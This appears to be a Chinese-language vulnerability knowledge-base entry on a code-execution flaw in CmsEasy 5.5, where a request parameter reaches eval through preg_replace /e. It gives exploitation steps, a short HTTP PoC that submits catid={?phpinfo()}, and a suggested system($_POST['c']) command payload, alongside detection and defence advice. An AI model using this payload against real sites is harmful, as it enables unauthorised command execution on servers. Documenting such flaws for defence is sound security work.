---
id: web-php-rce-cmseasy-getform-template-placeholder-eval
title: CmsEasy 5.5 表单字段默认值取自请求参数，getform 用 preg_replace /e 将 {?代码} 拼进 eval('return …') 执行
type: scenario
domain: web
path: web/php/rce
technique: cmseasy-getform-default-placeholder-preg-replace-eval
tags:
- php
- cmseasy
- cms
- preg-replace
- e-modifier
- eval
- code-execution
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
affected_versions: CmsEasy 5.5
verification:
  verified_by: V1185
  verified_at: '2026-12-13T19:55:18+08:00'
  notes: 已对照原文与图片核对 getform 默认值来源与 /e eval；已按原图修正 preg_replace 正则；未实测
url: /docs/web/php/rce/web-php-rce-cmseasy-getform-template-placeholder-eval/
draft: false
kb_aliases:
- CmsEasy getform 代码执行
- catid 模板占位符注入
- preg_replace e eval return
- 表单默认值 RCE
- phpinfo(): null
---

## 一句话结论

CmsEasy 5.5 后台表单渲染调用 `getform($name,...)` 时，对 `$form[$name]['default']` 执行 `preg_replace('/\{\?([^}]+)\}/e', "eval('return $1;')", $default)`；而管理模块的 `get_form()` 把 `'default' => get('catid')` 直接取自 GET/POST。提交 `catid={?phpinfo()}`（或任意 `{?代码}`）即可让 /e 修饰符把花括号内容拼进 `eval('return …')` 执行。

## 原理

- `get_form()` 为每个字段生成描述数组，`catid` 字段的 `default` 值为 `get('catid')`；`get()` 依次从 GET、POST、config、session 取值，因此 `catid` 完全可控。
- 渲染环节 `getform()` 对默认值套模板占位符替换：正则 `/\{\?([^}]+)\}/e` 匹配 `{?...}`（`\?` 在捕获组外）并把捕获组放入 `eval('return $1;')` 的替换串，`/e` 修饰符使替换串作为 PHP 代码执行（PHP 5.x 语义）。
- 模板占位符本意是支持默认值里的动态表达式，但输入源是请求参数，攻击者提交 `{?phpinfo()}` 就变成 `eval('return phpinfo();')`，直接执行。
- 环境为 PHP 5.6（/e 仍可用）；后台页面 `?case=manage&act=guestadd&manage=archive` 即可触发表单渲染，无需额外写权限。

## 触发条件

- CmsEasy 5.5（原文版本），PHP 5.x（支持 preg_replace /e）。
- 后台表单字段的 default 值来自 `get('catid')` 等请求可控来源。
- 能访问对应后台管理页面（原文环境使用后台会话）。

## 利用步骤

1. 登录/进入后台「内容管理–添加内容」页面（`case=manage&act=guestadd&manage=archive`）。
2. 在请求中提交 `catid={?phpinfo()}`（GET 或 POST，视 get() 取值顺序）。
3. 页面渲染表单时 getform 执行 `eval('return phpinfo();')`，输出 phpinfo 证明代码执行。
4. 将 `phpinfo()` 换成 `system($_POST['c'])` 等即可执行命令/写文件。

## PoC

```http
POST /index.php?case=manage&act=guestadd&manage=archive HTTP/1.1
Content-Type: application/x-www-form-urlencoded

catid={?phpinfo()}
```

响应中出现 phpinfo 页面（原环境 PHP 5.6.33）。

## 变体与关联

- 变体：其它字段若 default 也来自请求（typeid、topost 等）同样受影响；占位符格式随版本可能为 `{?...}` 或 `${...}`，以实际正则为谁。
- 关联：preg_replace /e 通用代码执行；变量覆盖/eval 组合（CmsEasy 后台其它功能也有类似模板渲染 sink）。
- 边界：PHP 7 移除 /e 后失效；default 改为固定值/转义后不可利用。

## 检测与防御

- 检测：后台表单请求参数值含 `{?`、`}` 等占位符；页面出现 phpinfo/命令输出；源码搜索 `preg_replace.*\/e` 与 `eval('return`。
- 防御：升级 PHP 7+/移除 /e（改 preg_replace_callback）；模板占位符只允许固定表达式白名单；表单默认值不要取自请求参数。
